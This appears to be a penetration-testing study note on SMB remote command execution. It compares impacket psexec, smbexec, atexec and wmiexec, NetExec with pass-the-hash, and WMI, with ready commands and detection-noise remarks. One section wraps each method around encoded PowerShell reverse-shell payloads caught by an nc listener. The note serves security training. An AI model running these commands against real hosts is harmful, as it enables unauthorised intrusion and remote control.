# SMB Remote Execution

## The idea

With **admin rights** on a Windows host (password or NTLM hash), SMB lets you run commands remotely. The tools differ in *how* they get code to run, and that changes noise, artifacts and reliability.

| Method    | How it works                                | Needs                  | Noise                        |
| --------- | ------------------------------------------- | ---------------------- | ---------------------------- |
| `psexec`  | uploads a service binary, creates a service | admin + writable share | high (service, file on disk) |
| `smbexec` | creates a service that runs `cmd.exe /Q /c` | admin                  | medium (service)             |
| `atexec`  | creates a scheduled task                    | admin                  | medium (task)                |
| `wmiexec` | creates a process via WMI                   | admin + 135/RPC        | low (no service)             |

## psexec

Uploads `RemComSvc.exe` to `ADMIN$`, registers it as a service, runs it. Gives a SYSTEM shell.

```shell
impacket-psexec <domain>/<user>:<pass>@<ip>
impacket-psexec -hashes :<nthash> <domain>/<user>@<ip>
```

> Leaves a binary on disk and a service entry. Often flagged by AV/EDR.

## smbexec

Creates a service whose binary path runs `cmd.exe` directly, so no file is uploaded. Use it when `ADMIN$` is not writable.

```shell
impacket-smbexec <domain>/<user>:<pass>@<ip>
impacket-smbexec -hashes :<nthash> <domain>/<user>@<ip>
```

## atexec

Creates a scheduled task that runs as SYSTEM, then reads the output.

```shell
impacket-atexec <domain>/<user>:<pass>@<ip> "whoami"
impacket-atexec -hashes :<nthash> <domain>/<user>@<ip> "whoami"
```

> Good when services are blocked but Task Scheduler is not.

## wmiexec

Runs a process through WMI. No service, no file on disk; output is written to a temp file and read back over SMB.

```shell
impacket-wmiexec <domain>/<user>:<pass>@<ip>
impacket-wmiexec -hashes :<nthash> <domain>/<user>@<ip>
```

> Needs 135 plus the dynamic RPC ports. See [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/135 WMI/WMI|WMI]].

## With nxc

One tool, switchable method:

```shell
nxc smb <ip> -u <user> -p '<password>' -x "whoami"                          # cmd
nxc smb <ip> -u <user> -p '<password>' -X "whoami" --exec-method smbexec    # PowerShell
nxc smb <ip> -u <user> -H <nthash> -x "whoami"                              # with hash
nxc smb <ip> -u <user> -p '<password>' -x "whoami" --exec-method atexec
nxc smb <ip> -u <user> -p '<password>' -x "whoami" --exec-method wmiexec
```

> If `--exec-method` is omitted, nxc tries `atexec` first.

## Choosing a method

1. `wmiexec` — quietest, works when 135 is open.
2. `atexec` — when services are blocked.
3. `smbexec` — when `ADMIN$` is not writable.
4. `psexec` — most reliable, but noisiest.

## Getting a shell

All of these run a single command. To get an interactive shell, run a reverse shell payload as that command.

```shell
impacket-psexec <domain>/<user>:<pass>@<ip> "powershell -e <base64>"
impacket-smbexec <domain>/<user>:<pass>@<ip> "powershell -e <base64>"
impacket-atexec <domain>/<user>:<pass>@<ip> "powershell -e <base64>"
impacket-wmiexec <domain>/<user>:<pass>@<ip> "powershell -e <base64>"
```

```shell
nxc smb <ip> -u <user> -p '<password>' -X "powershell -e <base64>" --exec-method smbexec
nxc smb <ip> -u <user> -H <nthash> -X "powershell -e <base64>"
```

```shell
wmic /node:<ip> /user:<domain>\<user> /password:<pass> process call create "powershell -e <base64>"
```

```powershell
Invoke-CimMethod -CimSession $session -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "powershell -e <base64>"}
```

> `psexec` and `smbexec` give a shell directly; `atexec` and `wmiexec` run the command and return output, so the payload must call back to a listener.

### Payloads

- **PowerShell base64** — encode with [[OSCP/TTP/🧩 Pre-exploitation/Shells/Windows/Windows Shells|Windows Shells]] or `revshells.com` (PowerShell #3 Base64).
- **PowerCat** — download cradle + reverse shell: [[OSCP/TTP/🧩 Pre-exploitation/Shells/Windows/Windows Shells|Windows Shells]].
- **msfvenom** — `windows/x64/shell_reverse_tcp` EXE or PS1: [[OSCP/TTP/Tool/Metasploit/Msfvenom|msfvenom]].
- **Metasploit handler** — catch the shell: [[OSCP/TTP/Tool/Metasploit/multi-handler|multi-handler]].
- **Other one-liners** — [[OSCP/TTP/🧩 Pre-exploitation/Client-side Attacks/Leveraging Macros/Payloads/Payload with escape trick|Payload with escape trick]].

### Listener

```shell
nc -lnvp <port>
rlwrap nc -lnvp <port>     # arrow keys and history
```

> Or use `evil-winrm` if 5985/5986 is open — no payload needed.

## Related

- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/Attacks/SMB Attacks|SMB Attacks]]
- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/Tools/NetExec|NetExec (nxc)]]
- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/135 WMI/WMI|WMI]]
